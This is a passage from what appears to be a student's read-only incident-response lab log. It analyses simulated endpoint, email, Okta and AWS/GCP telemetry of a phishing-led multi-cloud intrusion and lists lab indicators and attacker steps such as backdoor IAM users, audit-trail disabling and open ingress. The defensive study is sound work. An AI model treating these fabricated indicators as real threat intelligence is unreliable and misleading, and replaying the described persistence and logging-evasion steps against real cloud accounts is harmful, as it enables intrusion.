| 8:13:12 PM                            | `psharma` / `win11d` | T1562 security-tool tampering command                             | `false_positive`; Not Actioned       |
| 8:22:48 PM                            | `ceo` / `win11b`     | T1059 execution detection for `C:\Users\ceo\Downloads\report.exe` | `in_progress`; Not Actioned          |
| 8:31:12 PM                            | `ceo` / `win11b`     | T1562 security-tool tampering command                             | `in_progress`; Blocked and Killed    |

- **CEO assessment:** `win11b` is a priority suspected-affected endpoint with direct detections involving `report.exe`, document collection/staging, and security-tool tampering. Full compromise and attacker success remain unconfirmed.
- **CEO outcome limitations:** Not Actioned does not prove payload success; Blocked and Killed does not establish complete prevention of all related activity. Copied files, C2 activity, and exfiltration from `win11b` were not established.
- **CEO identity limitation:** Endpoint activity in the `ceo` user context does not establish takeover of the CEO Okta account.
- **Artifact limitations:** The `report.exe` SHA-256 is the known empty-input hash and remains a lab artifact. Its PowerShell-themed detection label does not override the recorded `report.exe` filename and command line.
- **Priya assessment:** All three `win11d` detections were dispositioned `false_positive`, materially reducing confidence in an attack-related interpretation. The host remains in contextual scope, but compromise is not established.
- **Encoded PowerShell:** The encoded value statically decoded only to `Invoke-WebRequest`, with no URL or arguments. No payload download or execution was established.
- **SMB limitation:** The administrative-share detection did not establish a validated destination, successful authentication, share access, or lateral movement. It was Blocked and Killed and dispositioned false_positive.
- **Tampering limitation:** The security-tool commands on both hosts do not prove that Defender monitoring was disabled.
- **Scope expansion:** `win11b` and `win11d` are now directly in scope for review. Their presence does not prove one operator caused all endpoint activity or that the additional Okta accounts were taken over.
- **Timestamp limitation:** Displayed FirstBehavior values were June 2, TimeGenerated was December 5 for all six records, and nested raw timestamps used 2026-02-06. The ordering is provisional and endpoint-only; the fields are not reconciled.
- **Exfiltration assessment:** Unchanged. No transmitted content, successful transfer, or attacker receipt was established.
- **Next step:** Inspect the SecurityAlert records referencing `psharma` and `ceo` to determine whether they corroborate these detections, duplicate them, or provide additional events and incident context.
- **Screenshot:** `evidence/screenshots/P2-E33-ceo-psharma-endpoint-detections.png`.

### P2-E34 — SecurityAlert correlation for `ceo` and `psharma` (Q52)

- **Duplicate handling:** The student supplied the same Q52 output twice. It was analyzed once.
- **Observed result:** Eleven distinct SystemAlertId values were returned: five direct CrowdStrike-named endpoint alerts, four custom Lab Stage 2 execution alerts, and two Lab Stage 10 phishing alerts.
- **Status distribution:** Eight alerts were New and three were Resolved. All had IsIncident = false; ExtendedProperties linked them to incidents rather than making each alert an incident itself.
- **Identity reconciliation:** Five alerts referenced psharma and six referenced ceo, reconciling with Q48/Q49. No alert contained both psharma and ceo.
- **Direct endpoint correlation:** Five direct alerts aligned with five Q50 detections by host, account, behavior, and tactic: three psharma/win11d alerts and two ceo/win11b alerts. They are likely alternate alert representations, not additional attacks. Exact CrowdStrike behavior-ID joins were not returned.
- **Collection coverage:** No corresponding SecurityAlert was returned for the ceo/win11b xcopy collection detection.
- **Custom execution alerts:** Four generic Stage 2 alerts contained host/account and execution classifications but no process-level details. Two October alerts were Resolved, and two December alerts were New. They were not automatically mapped to individual Q50 records.
- **Phishing alerts:** Two alerts associated mirage and the CEO mailbox with a phishing-campaign description. They did not identify messages, attachments, user interaction, mailbox access, or two necessarily separate campaigns.
- **Incident correlation:** The December phishing alert and December custom CEO execution alert shared IncidentId 52702. This is an analytic association, not independent proof that a particular email caused endpoint execution.
- **Compromised-entity limitation:** Roles = Compromised in direct-alert entity JSON is enrichment, not independent proof of account or host compromise.
- **CEO assessment:** win11b remains a priority suspected-affected endpoint. Report.exe was Not Actioned with in_progress status, so payload objectives and exfiltration remain unconfirmed.
- **Priya assessment:** New alert workflow status and Compromised roles do not override the three underlying CrowdStrike false_positive dispositions. win11d and the account remain under validation, not confirmed compromised.
- **Workflow limitation:** New does not prove an ongoing attack, and Resolved does not prove benign activity. No useful Classification or Determination was displayed.
- **Technique limitation:** Custom and direct alerts classified some execution activity differently; labels were not merged into a single oversimplified technique conclusion.
- **Timestamp limitation:** October StartTime values, December processing/generation values, June FirstBehavior values, and conflicting nested timestamps remain separate. No unified chronology was inferred.
- **Exfiltration assessment:** Unchanged. No transferred content, successful transfer, or attacker receipt was established.
- **Next step:** Inspect the email-security records containing psharma or ceo to identify actual messages, recipients, verdicts, actions, attachments, and source overlap.
- **Screenshot:** `evidence/screenshots/P2-E34-ceo-psharma-security-alerts.png`.

### P2-E35 — Email-security evidence for `psharma` and `ceo` (Q53)

- **Duplicate handling:** The student supplied the same Q53 output twice. It was analyzed once.
- **Observed result:** Five distinct returned message records: two associated with `psharma` and three with `ceo`.
- **Held Priya message:** `it-support@pkwork-hr.com`, source `198.51.100.42`, subject `IT: Urgent Password Reset Required`, attachment `report.exe`, verdict Malicious 97, action Hold, and SPF/DKIM/DMARC Fail/Fail/Fail. This reconciles with the previously reviewed held message.
- **Held-message limitation:** The evidence does not establish mailbox delivery, opening, attachment execution, or a connection to the detections on `win11d`.
- **Allowed Priya phishing message:** Message ID `c1a2b3d4-phsh-0007-bbbb-000000000007` was from `hr-payroll@pkwork-hr-portal.xyz`, source `185.220.101.55`, with subject `HR: Your October pay stub is ready for review`, attachment `October-PayStub-2026.pdf`, verdict Phishing 94, action Allow, and SPF/DKIM/DMARC Fail/None/Fail.
- **CEO credential-reset phishing:** Message ID `c1a2b3d4-phsh-0003-bbbb-000000000003` was from `urgent-security@m1crosoft-support.xyz`, source `91.219.236.100`, with an account-reset URL, verdict Phishing 96, action Allow, and SPF/DKIM/DMARC Fail/None/Fail.
- **CEO SharePoint-themed phishing:** Message ID `c1a2b3d4-phsh-0008-bbbb-000000000008` was from `sharepoint-notify@sh4repoint-pkwork.xyz`, source `185.220.101.55`, with attachment `Q4-Board-Meeting-Agenda.docx` and a download URL, verdict Phishing 93, action Allow, and SPF/DKIM/DMARC Fail/None/Fail.
- **CEO exposure assessment:** Two allowed phishing-classified messages directly targeted the CEO mailbox. Message opening, URL interaction, attachment execution, credential entry, and account compromise remain unknown.
- **Report.exe attribution:** Neither CEO phishing record contained `report.exe`. The delivery source of `C:\Users\ceo\Downloads\report.exe` remains unknown, and neither message was causally linked to the `win11b` detections.
- **Clean internal message:** `mirage@pkwork.onmicrosoft.com` sent `Weekly Status Update` to the CEO. It was classified Clean 0, allowed, and passed SPF/DKIM/DMARC. It was not counted as phishing. Mirage's broader investigation status alone does not make this message malicious.
- **Allow-action limitation:** An Allow action indicates an email-security handling decision and delivery-control concern, not proof of user interaction or successful payload execution.
- **Infrastructure correlations:** `91.219.236.100` recurred in failed AWS/denied GCP activity, and `185.220.101.55` recurred in the AWS encoded user-data command. These are correlation points, not attribution or proof of a causal relationship.
- **Alert-correlation limitation:** Q53 does not identify which messages generated the Stage 10 alerts. The CEO phishing messages used different sender domains, so this result alone does not validate the alerts' same-domain aggregation description.
- **Other-account scope:** Priya and the CEO are directly in scope through identity and email targeting. CEO priority is increased by the additional `win11b` detections, but neither account takeover nor a complete email-to-endpoint causal chain is established.
- **Timestamp limitation:** Q53 returned table TimeGenerated values, not independently validated original send/receipt times. These records were not inserted into the incident chronology.
- **Exfiltration assessment:** Unchanged. No transferred content, completed transfer, or attacker receipt was established.
- **Next step:** Review endpoint and network telemetry for `win11b` and `win11d` beyond identity-string matches to assess C2, lateral movement, and possible exfiltration.
- **Screenshot:** `evidence/screenshots/P2-E35-ceo-psharma-email-records.png`.

### P2-E36 — Host-scoped CrowdStrike review for `win11b` and `win11d` (Q54B)

- **Query correction:** `ComputerName` was not a valid column. The successful query extracted `HostInfo.hostname`. The command-line column was `Cmdline`, not `CommandLine`.
- **Observed result:** Six detections were returned: three for `win11b` / `10.0.1.51` and three for `win11d` / `10.0.1.54`.
- **Deduplication:** The six DetectionId values matched the six Q50 records. No additional detections, usernames, or C2 detections were returned for either host.
- **win11b detections:** Document collection/staging at displayed FirstBehavior 8:02:24 PM, report.exe execution at 8:22:48 PM, and security-tool tampering at 8:31:12 PM on June 2. Outcomes were respectively Blocked and Killed, Not Actioned, and Blocked and Killed; statuses were new, in_progress, and in_progress.
- **win11b assessment:** The host remains a priority suspected-affected endpoint. Successful payload objectives, C2, exfiltration, and complete prevention or compromise are not established.
- **win11d detections:** SMB administrative-share, encoded PowerShell, and security-tool tampering detections at displayed FirstBehavior 8:07:12 PM, 8:12:00 PM, and 8:13:12 PM on June 2. All three retained false_positive dispositions.
- **win11d assessment:** The host remains under contextual review. No additional host-scoped detections overcome the uncertainty created by the false-positive dispositions.
- **Coverage limitation:** Host-scoped review covered currently visible CrowdStrike detections under the portal scope, not all possible process, network, authentication, or historical activity.
- **Sequence limitation:** Displayed FirstBehavior ordering does not establish one attacker path between hosts or causation between detections. TimeGenerated remains December 5 for all six records, and raw timestamp conflicts remain unresolved.
- **Identity limitation:** Endpoint detections do not establish takeover of the corresponding Okta accounts.
- **Exfiltration assessment:** Unchanged. No additional C2 or data-transfer evidence was returned.
- **Next step:** Query `CommonSecurityLog` for source IP `10.0.1.51` and `10.0.1.54` to assess outbound traffic, C2 indicators, and any data-volume evidence.
- **Screenshot:** `evidence/screenshots/P2-E36-additional-host-detections.png`.

### P2-E37 — No matching firewall source records for additional host IPs (Q55)

- **Query:** `CommonSecurityLog` filtered to `SourceIP in ("10.0.1.51", "10.0.1.54")`, summarized by source, destination, and device action.
- **Observed result:** Zero rows were returned under the current portal scope.
- **Meaning:** No matching firewall source records or sent-byte totals were available for the recorded local IPs of `win11b` and `win11d`.
- **Evidence limitation:** This does not prove absence of network activity, C2, payload execution, or exfiltration. Firewall coverage, telemetry routing, addressing, and temporal coverage remain unvalidated.
- **win11b assessment:** Remains a priority suspected-affected endpoint because of its direct CrowdStrike detections. Network C2 and exfiltration outcomes remain unknown.
- **win11d assessment:** Remains under contextual review, with all three detections dispositioned false_positive and no firewall corroboration from this query.
- **Exfiltration assessment:** Unchanged. No additional network-transfer evidence was found for either host.
- **Next step:** Check whether these hosts or IPs appear in SecurityAlert or broader CrowdStrike fields beyond the host-scoped detection review, while avoiding repeated confirmation of already documented records.

### P2-E38 — Additional-host cross-source coverage check (Q56)

- **Query:** Scoped search for `win11b`, `win11d`, `10.0.1.51`, and `10.0.1.54` across the eight established evidence tables.
- **Observed result:** Only two tables returned matches: `SecurityAlert` with 9 records and `CrowdStrikeDetections` with 6 records.
- **CrowdStrike reconciliation:** The six matches are consistent with the six host-scoped detections already reviewed in Q50/Q54B.
- **SecurityAlert reconciliation:** The nine matches are consistent with five direct CrowdStrike-named alerts and four custom Lab Stage 2 execution alerts for these hosts. They are not nine additional attacks.
- **Excluded known alerts:** The two phishing-campaign alerts associated with the CEO mailbox did not contain either hostname and were therefore not expected in this host/IP search.
- **No additional source matches:** No references were returned from CommonSecurityLog, AWSCloudTrail, GCPAuditLogs, OktaV2_CL, SEG_MailGuard_CL, or MailGuard365_Threats_CL.
- **Coverage limitation:** This was a literal string search over selected tables and identifiers under the current portal scope. It does not rule out activity under other identifiers, missing telemetry, or events outside the visible dataset.
- **win11b assessment:** Remains a priority suspected-affected endpoint based on direct detections for report.exe, collection, and security-tool tampering. C2, payload objectives, and exfiltration remain unconfirmed.
- **win11d assessment:** Remains under review with uncertain incident relevance because all three detections are false_positive-dispositioned. It is not a confirmed compromised endpoint.
- **Exfiltration assessment:** Unchanged. No new network-transfer or data-content evidence was found.
- **Next step:** Consolidate confirmed findings, likely assessments, unresolved questions, scope, and response recommendations for the final report.
- **Screenshot:** `evidence/screenshots/P2-E38-additional-host-coverage.png`.

## Part 2 consolidated assessment and homework answers (post-Q56)

### Assessment boundary

This consolidation covers telemetry reviewed under the current portal scope. It is not proof of exhaustive environment-wide coverage, and it does not establish a common human operator or a reconciled cross-source chronology.

### Homework answers

1. **Was exfiltration successful, and what was exfiltrated?**
   - Successful exfiltration remains unconfirmed. Firewall telemetry confirms 17 allowed records and approximately 183.0 decimal MB of reported sent volume from `10.0.1.50` to C2-associated destination `192.0.2.100`, plus a separate spyware/C2 alert.
   - Transferred content, attacker receipt, and completion are unknown.
   - AWS `GetObject` requests targeted three objects in `corp-data-prod`; GCP authorized object reads targeted three objects in `pocaas-confidential-data`. These are data-access targets, not confirmed exfiltrated files, and no evidence links them to the endpoint traffic.

2. **Was MFA involved in the Okta login?**
   - The reviewed Mirage Okta session recorded `PASSWORD`. No Mirage authentication-via-MFA event appeared among the 36 visible Okta records.
   - MFA requirement, challenge, validation, bypass, and trusted-session context remain unknown.
   - The session and subsequent administrative pattern strongly support likely compromise or abuse of the Mirage identity, not a proven access method.
   - Successful AWS console logins for Mirage and backdoor-svc separately recorded `MFAUsed = No`; this must not be conflated with Okta.

3. **Why was the API token created?**
   - Okta's `Backdoor API Token` was likely intended for persistent or programmatic access, reducing reliance on interactive login.
   - Token scope, use, accessed resources, current status, and revocation remain unknown. It is separate from AWS and GCP credentials.

4. **Were other accounts affected?**
   - `psharma` was directly targeted by an MFA-factor deactivation and `ceo` by an MFA reset-all, both attributed to Mirage. Both also received phishing-classified email.
   - Neither Okta account takeover is established.
   - `win11b` is a priority suspected-affected endpoint because of report.exe, collection, and tampering detections. `win11d` remains uncertain because all three detections are false_positive-dispositioned.
   - `aturner`, `spatel`, `jliu`, Bob Jones, and Jane Smith remain contextual rather than confirmed affected accounts.

### Confidence summary

- **Confirmed telemetry:** Endpoint detections, network traffic and C2 alert, Okta administrative events, successful AWS console logins, AWS/GCP backdoor-credential metadata, and phishing/MFA targeting of additional accounts.
- **Likely:** Mirage identity compromise/abuse, coordinated multi-cloud intrusion activity, persistence, reconnaissance/scanning-like behavior, unauthorized compute abuse, and win11b endpoint impact.
- **Unknown:** Exfiltration success/content, initial email causality, reconciled chronology, Okta MFA bypass, Priya/CEO account takeover, outcomes of requests without response evidence, actual cryptomining, logging loss, deployment authorization, and human attribution.

### Recommended next actions

- Preserve evidence and validate current state through authorized response procedures.
- Prioritize endpoint review of `win11a` and `win11b`; separately validate `win11d`.
- Review Okta sessions, privileges, token, and MFA state for Mirage, Priya Sharma, and the CEO account.
- Review AWS/GCP backdoor identities, credentials, privileges, exposed infrastructure, compute resources, and logging changes.
- Validate cloud object-access outcomes with cloud and data owners.
- Review allowed phishing-message handling and possible user interaction without assuming execution.

No containment, account, cloud, endpoint, email, or logging changes were performed during this read-only investigation.

## Part 3 — Cloud evidence validation and deeper analysis

Part 3 uses the existing AWS and GCP investigation as its evidence base. Previously completed queries are not rerun merely to reproduce known results. Additional work focuses on validation, remaining evidence gaps, outcome limitations, and reporting quality. Teaching-guide sequences are treated as analytical themes, not validated timestamps or automatic proof of attacker success.

### P3-E01 — AWS identity and principal-type distribution (Q57)

- **Evidence source:** All visible `AWSCloudTrail` records under the current portal scope, summarized by `UserIdentityUserName` and `UserIdentityType`.
- **Observed result:** Six identity/type groups totaling 47 records were returned.

| UserIdentityUserName | UserIdentityType | Records |
| -------------------- | ---------------- | ------: |
| `mirage`             | `IAMUser`        |      25 |
| `deploy-svc`         | `IAMUser`        |       6 |
| `jane.smith`         | `IAMUser`        |       6 |
| `bob.jones`          | `IAMUser`        |       5 |
| `backdoor-svc`       | `IAMUser`        |       3 |
| `eve.hacker`         | `IAMUser`        |       2 |

- **Reconciliation:** The six usernames and total of 47 records match Q42/Q43. No additional username or identity-type group was identified.
- **Principal-type finding:** Every returned group was classified as `IAMUser`. A service-like username such as `deploy-svc` does not change that recorded type or prove whether a human or automation operated it.
- **AssumeRole limitation:** Q45 returned temporary credential metadata for a DeployRole session, but Q57 contains no separate assumed-role actor group. This does not prove temporary credentials were unused or that other deploy-svc operations used the role.
- **Scope assessment:** Mirage and backdoor-svc remain the primary AWS compromise/abuse threads. Deploy-svc requires contextual validation; Jane Smith and Bob Jones remain contextual; eve.hacker's two records were failed console-authentication attempts.
- **Count limitation:** Record counts are not incident counts, unique attacker actions, or measures of compromise severity.
- **Next step:** Revalidate the AWS CreateUser request and response to distinguish the actor, created identity, and strength of creation evidence.
- **Screenshot:** `evidence/screenshots/P3-E01-aws-identity-summary.png`.

### P3-E02 — AWS CreateUser actor and returned identity validation (Q58)

- **Observed result:** One visible `CreateUser` record was returned.
- **Event identity:** `a1b2c3d4-0004-4000-8000-000000000004`.
- **Recorded actor:** `mirage`, with `UserIdentityType = IAMUser`.
- **Requested and returned identity:** Both `RequestedUser` and `ReturnedUser` were `backdoor-svc`.
- **Returned metadata:** User ID `AIDAJEXAMPLEBACKDOOR` and ARN `arn:aws:iam::123456789012:user/backdoor-svc`.
- **Assessment:** The matching requested and returned identity fields strongly support that AWS processed the request and returned creation metadata for `backdoor-svc`. This finding relies on response metadata, not merely the operation name or blank error fields.
- **Persistence interpretation:** In the incident context, creation of this identity is strongly consistent with an AWS persistence mechanism. Separate evidence returned access-key and login-profile metadata and explicitly recorded two successful backdoor-svc console logins without MFA.
- **Chronology limitation:** All visible AWS records share `TimeGenerated = Dec 5, 2026 7:17:32 PM`. Investigation order and event-ID numbering do not prove that identity creation preceded credential creation or console use.
- **Attribution limitation:** CloudTrail attributes the actor to the Mirage IAM identity, not to a proven human operator. Authorization by Mirage, credential-acquisition method, and who controlled the account remain unknown.
- **Current-state limitation:** Present existence, current permissions, current credentials, and subsequent resource changes were not established by this historical query.
- **Privilege limitation:** This event does not establish whether the separate AdministratorAccess attachment request succeeded.
- **Next step:** Validate the AttachUserPolicy target and requested policy, distinguishing the permission request from evidence of its successful application.
- **Screenshot:** `evidence/screenshots/P3-E02-aws-create-user-validation.png`.

### P3-E03 — AWS AdministratorAccess attachment request validation (Q59)

- **Observed result:** One visible `AttachUserPolicy` record was returned.
- **Event identity:** `a1b2c3d4-0006-4000-8000-000000000006`.
- **Recorded actor:** `mirage`, with identity type `IAMUser`.
- **Target identity:** `backdoor-svc`.
- **Requested policy:** `arn:aws:iam::aws:policy/AdministratorAccess`.
- **Response and errors:** No `ResponseElements`, `ErrorCode`, or `ErrorMessage` values were displayed.
- **Validated relationship:** Activity attributed to Mirage requested that the newly identified backdoor-svc identity receive the AWS-managed AdministratorAccess policy.
- **Assessment:** In combination with identity and credential creation, this request strongly supports an effort to establish a persistent, highly privileged AWS access path.
- **Outcome limitation:** Successful policy attachment, effective administrative privileges, and current policy state remain unconfirmed. Blank error fields were not treated as proof of success.
- **Activity limitation:** Successful backdoor-svc console logins and the DescribeInstances request do not independently prove administrative privileges or use of AdministratorAccess.
- **Chronology limitation:** All visible AWS records share the same TimeGenerated. Identity creation, privilege request, credential creation, and console use cannot be ordered using this field or event-ID numbering.
- **Current-state requirement:** Determining whether the policy was actually attached requires authoritative current-state evidence or additional historical outcome telemetry, neither of which was obtained in this read-only investigation.
- **Next step:** Validate the CloudTrail StopLogging and DeleteTrail requests and assess whether any returned evidence confirms logging disruption.
- **Screenshot:** `evidence/screenshots/P3-E03-aws-policy-attachment-request.png`.

### P3-E04 — AWS CloudTrail logging-change requests and outcome limits (Q60)

- **Observed result:** Two visible CloudTrail change records were returned, both attributed to `mirage` as an IAMUser and both targeting `management-events-trail`.
- **StopLogging:** Event `a1b2c3d4-0016-4000-8000-000000000016` requested `StopLogging` with request `{"name":"management-events-trail"}`.
- **DeleteTrail:** Event `a1b2c3d4-0021-4000-8000-000000000021` requested `DeleteTrail` with the same trail name.
- **Response and errors:** No `ResponseElements`, `ErrorCode`, or `ErrorMessage` values were displayed for either record.
- **Assessment:** The two distinct requests targeting the same audit trail strongly support concern about attempted interference with AWS audit visibility in the incident context.
- **Outcome limitation:** Actual logging cessation, trail deletion, interruption duration, affected services/regions, alternative log coverage, and current trail state remain unknown. Blank response/error fields were not treated as proof of success or failure.
- **Evidence-destruction limitation:** Neither request inherently proves deletion of previously collected logs or destruction of evidence.
- **Surviving-record limitation:** Continued visibility of these records does not establish that the requests failed; recording timing, duplicate destinations, other telemetry, and dataset coverage may preserve evidence despite later disruption.
- **Chronology limitation:** Both records share the same TimeGenerated as all visible AWS records. StopLogging cannot be placed before DeleteTrail, and neither can be ordered relative to IAM, storage, compute, or console activity.
- **Response consideration:** Recommend authorized validation of trail state, alternate destinations, and logging continuity before drawing conclusions about visibility gaps or performing remediation.
- **Next step:** Validate the AuthorizeSecurityGroupIngress request and response, including the exact protocol/source scope and the strength of the returned outcome evidence.
- **Screenshot:** `evidence/screenshots/P3-E04-aws-cloudtrail-change-requests.png`.

### P3-E05 — AWS unrestricted-ingress request and explicit response (Q61)

- **Observed result:** One visible `AuthorizeSecurityGroupIngress` record was returned.
- **Event identity:** `a1b2c3d4-0009-4000-8000-000000000009`.
- **Recorded actor:** `mirage`.
- **Target security group:** `sg-0a1b2c3d4e5f67890`.
- **Requested protocol scope:** `IpProtocol = -1`, representing all protocols and ports.
- **Requested source scope:** `CidrIp = 0.0.0.0/0`, representing every IPv4 source address.
- **Response:** `ResponseElements` contained `requestId = abcd-1234` and `return = true`. No error values were displayed.
- **Assessment:** The response supports successful processing of a request to authorize unrestricted IPv4 ingress on the specified security group. This is stronger outcome evidence than an operation name or blank error field alone.
- **Exposure limitations:** Security-group/resource attachment, public addressing, routing, network ACLs, host controls, listening services, actual internet reachability, attacker connections, and current rule state remain unknown.
- **Instance limitation:** The record does not establish that this security group was attached to the five GPU instances returned by RunInstances.
- **Traffic-direction limitation:** This event concerns inbound access. It does not establish outbound data transfer or exfiltration.
- **Chronology limitation:** All visible AWS records share the same TimeGenerated. The event cannot be ordered after IAM or logging changes based on the teaching sequence or event-ID numbering.
- **Response consideration:** Recommend authorized validation of the rule's resource attachments, effective network path, current state, and any associated connections before remediation.
- **Next step:** Validate the three AWS S3 GetObject requests and their available outcome evidence.
- **Screenshot:** `evidence/screenshots/P3-E05-aws-security-group-exposure.png`.

### P3-E06 — AWS S3 object-read validation and deployment distinction (Q62)

- **Observed result:** Four visible `GetObject` records were returned: three attributed to `mirage` and one to `deploy-svc`.
- **Mirage targets:** All three used source `198.51.100.42`, principal ARN `arn:aws:iam::123456789012:user/mirage`, and bucket `corp-data-prod`. Object keys were `finance/2026-budget-final.xlsx`, `hr/employee-records-full.csv`, and `secrets/api-keys-production.json`.
- **Deployment read:** A separate record attributed to `deploy-svc` used source `10.0.5.100` and targeted `config/app-settings.json` in `deploy-artifacts-prod`.
- **Response and errors:** No `ResponseElements`, `ErrorCode`, or `ErrorMessage` values were displayed for the four records.
- **Assessment:** The three Mirage-attributed requests targeted sensitive-looking financial, employee/HR, and API-credential objects. They remain targets of object-read API requests, not confirmed exfiltrated files.
- **Deployment distinction:** The deploy-svc request differs in actor, source, bucket, and deployment context. It remains a separate validation thread and was not counted as a fourth suspicious data-theft target.
- **Outcome limitation:** Object existence, authorization, request success, complete content retrieval, viewing of content, and subsequent transfer outside AWS remain unknown. Blank error fields were not treated as proof of success.
- **Exfiltration limitation:** No evidence links these objects to the approximately 183 MB of endpoint-to-C2 traffic, the GCP objects, or any external destination. Attacker receipt and specific exfiltrated content remain unknown.
- **Chronology limitation:** All four records share the same TimeGenerated. Sorting by actor/bucket/object does not establish event order.
- **Response consideration:** Recommend authorized validation of object-access outcomes and sensitivity with cloud/data owners without unnecessarily opening the referenced objects.
- **Next step:** Validate subsequent backdoor-svc use through console-login outcomes and the DescribeInstances request.
- **Screenshot:** `evidence/screenshots/P3-E06-aws-s3-object-read-validation.png`.

### P3-E07 — AWS backdoor-svc authentication and discovery validation (Q63)

- **Observed result:** Three visible AWS records were attributed directly to `backdoor-svc`: two ConsoleLogin records and one DescribeInstances record.
- **Common context:** All three identified principal ARN `arn:aws:iam::123456789012:user/backdoor-svc`, region `eu-west-1`, access-key ID `AKIAI99ATTACKKEY`, `SessionMfaAuthenticated = false`, `RequestParameters = {}`, and `TimeGenerated = Dec 5, 2026 7:17:32 PM`.
- **First console login:** Event `a1b2c3d4-0030-4000-8000-000000000030` used source `198.51.100.42` and a Windows browser user agent. `ConsoleOutcome = Success` and `MFAUsed = No`.
- **Second console login:** A record with blank AwsEventId used source `203.0.113.77` and an X11/Linux browser user agent. `ConsoleOutcome = Success` and `MFAUsed = No`. The blank identifier was preserved without inventing a replacement.
- **Backdoor-use assessment:** The two explicit success responses support actual AWS console access attributed to the backdoor identity, rather than merely the existence of unused persistence artifacts.
- **MFA finding:** No MFA was recorded as used for either successful backdoor AWS console login. Whether MFA was configured, required, disabled, or bypassed remains unknown. This does not change the separate Okta MFA assessment.
- **DescribeInstances:** A third record used source `203.0.113.77` and an AWS CLI describe-instances user agent. It supports an EC2 discovery API request attributed to the backdoor identity.
- **Discovery limitations:** Returned instance information, request success, subsequent actions, and effective administrative privileges remain unknown. DescribeInstances does not itself create, modify, or terminate instances.
- **Source/device limitation:** Two login records and their different source/user-agent contexts do not establish two attackers, devices, or compromises. Region and IP values do not establish physical location or human attribution.
- **Chronology limitation:** All visible AWS records share the same TimeGenerated. Identity creation, credential creation, console access, and discovery cannot be ordered using timestamps or event-ID numbering.
- **Overall persistence assessment:** Identity and credential response metadata, an administrative-policy attachment request, and explicit successful backdoor console access strongly support a persistent AWS access path that was subsequently used. Successful AdministratorAccess attachment and administrative actions remain unconfirmed.
- **Next step:** Consolidate the Part 3 AWS/GCP conclusions and update the professional report without adding further queries unless new evidence requires one.
- **Screenshot:** `evidence/screenshots/P3-E07-aws-backdoor-usage-validation.png`.

## Part 3 consolidated cloud assessment

### Assessment boundary

Part 3 completed Q57–Q63 as focused validation of the existing AWS evidence and consolidated the earlier GCP investigation. The guide's cloud-attack sequence was used as an investigative model, not as a validated chronology or automatic proof of successful outcomes. Findings apply to the visible datasets under the current portal scope.

### AWS conclusions

- **Identity and persistence:** Mirage was the recorded CreateUser actor, and returned metadata identified `backdoor-svc`. Separate response metadata returned an active access-key response and login-profile details for that identity.
- **Privilege:** Mirage-attributed activity requested AdministratorAccess for backdoor-svc. No response or independent state evidence confirmed successful attachment or effective administrative privileges.
- **Backdoor use:** Two explicit ConsoleLogin Success responses were recorded for backdoor-svc, both with MFAUsed = No and SessionMfaAuthenticated = false. A separate DescribeInstances request was also attributed to the identity.
- **Defense evasion:** StopLogging and DeleteTrail requests targeted management-events-trail. Actual logging cessation, trail deletion, visibility gaps, and evidence destruction remain unknown.
- **Network exposure:** An ingress request specified all protocols/ports from 0.0.0.0/0 for sg-0a1b2c3d4e5f67890 and returned true. This supports a successfully processed authorization request, not actual resource reachability or attacker connections.
- **Compute:** RunInstances returned five GPU-instance IDs, and encoded user data referenced a remote script. Workload, user-data modification/execution, instance state, costs, and cryptomining remain unconfirmed.
- **Storage:** Three Mirage-attributed GetObject requests targeted sensitive-looking objects in corp-data-prod. Object retrieval, content, external transfer, and attacker receipt remain unknown.
- **Chronology:** All 47 visible AWS records share TimeGenerated Dec 5, 2026 7:17:32 PM. Event-ID numbering and teaching order do not establish operational sequence.

### GCP conclusions

- Response metadata identified backdoor-svc-gcp and service-account key abc123def456; no private key material was exposed in the reviewed output.
- A returned project policy contained an Owner binding for the backdoor service account. A separate TokenCreator request targeting deploy-pipeline had an empty response and remains outcome-unconfirmed.
- Firewall and GPU-instance operations returned resource links for the initial resources. A later crypto-miner-03 request was attributed directly to backdoor-svc-gcp but had an empty response.
- Authorized storage reads targeted sensitive-looking objects, while logging-sink deletion/disablement requests had empty responses. Complete object retrieval, exfiltration, logging changes, and evidence loss remain unknown.
- GCP Timestamp values support a provisional GCP-only sequence on October 2, 2026. The shared December TimeGenerated values must remain separate, and no cross-cloud chronology is inferred.

### Overall assessment

The combined evidence supports a likely multi-stage, multi-cloud compromise involving identity abuse, persistence, privilege-expansion attempts or outcomes, infrastructure exposure, compute-resource abuse concerns, storage targeting, and interference with security visibility. Actual backdoor-account use is strongly supported in AWS and represented by attributed activity in GCP.

The evidence does not establish one human operator, real-world attribution, success of every requested operation, actual cryptomining, complete cloud-object retrieval, successful exfiltration, logging loss, or a reconciled cross-source chronology.

### Recommended cloud response priorities

1. Preserve evidence and validate current cloud state before remediation.
2. Prioritize authorized review of backdoor-svc, backdoor-svc-gcp, their credentials, privileges, and subsequent use.
3. Validate the AWS AdministratorAccess and GCP TokenCreator outcomes.
4. Review effective network exposure, compute state/workloads, startup configuration, and costs.
5. Validate trail/sink state, alternative destinations, and logging continuity.
6. Coordinate with cloud/data owners to assess object-access outcomes and sensitivity without unnecessary data exposure.
7. Validate deployment identities and workflows separately rather than assuming maliciousness.
8. Keep cloud object-read activity distinct from confirmed exfiltration and from the endpoint-to-C2 traffic.

No cloud, identity, endpoint, logging, or data-remediation actions were performed during this read-only investigation.

## Part 4 — Final scoping, hunting, incident review, and response analysis

Part 4 treats guide statements about additional phishing waves, `jliu`, server-side activity, detection gaps, and incident separation as hypotheses to validate. Expected results are not evidence.

### P4-E01 — Exact search for the guide's later phishing domain (Q64)

- **Query:** `search in (MailGuard365_Threats_CL) "pkwork-hr.xyz"`.
- **Observed result:** Zero records were returned under the current portal scope.
- **Indicator discrepancy:** The guide specifies `pkwork-hr.xyz`, while earlier observed email indicators included `pkwork-hr.com` and `pkwork-hr-portal.xyz`. These domains were not treated as interchangeable.
- **Interpretation:** The exact guide domain was not found in the visible threat-email table. This does not prove absence of a broader campaign, second wave, or related telemetry under another domain or source.
- **Next step:** Search for the `pkwork-hr` substring to identify actual related sender domains and recipients before assessing campaign scope.

### P4-E02 — Multi-recipient HR-themed phishing cluster (Q65)

- **Observed result:** Two distinct `MailGuard365_Threats_CL` records containing `pkwork-hr` were returned, both using sender domain `pkwork-hr-portal.xyz`.
- **Mirage message:** Message ID `c1a2b3d4-phsh-0006-bbbb-000000000006` was sent from `hr-benefits@pkwork-hr-portal.xyz` to `mirage@pkwork.onmicrosoft.com`, with subject `HR: Updated benefits enrollment - action needed`, attachment `Benefits-Enrollment-2026.xlsx`, verdict `Phishing`, confidence 90, and action `Allow`. It also contained `https://pkwork-hr-portal.xyz/benefits`.
